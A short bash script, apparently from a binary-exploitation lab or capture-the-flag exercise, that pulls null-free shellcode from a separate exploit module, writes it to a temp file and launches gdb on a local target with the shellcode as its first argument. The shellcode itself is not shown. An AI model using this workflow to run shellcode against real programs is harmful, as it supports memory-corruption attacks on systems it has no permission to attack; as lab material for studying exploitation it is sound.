#!/bin/bash

# Extract shellcode from the exploit script
SHELLCODE=$(python3 -c "
from argv_shellcode_exploit import create_null_free_shellcode
shellcode = create_null_free_shellcode()
print(shellcode.hex())
")

# Convert hex to binary and save to file
echo "$SHELLCODE" | xxd -r -p > /tmp/shellcode.bin

# Launch GDB with the target and shellcode as argv[1]
exec gdb --args ./target "$(cat /tmp/shellcode.bin)"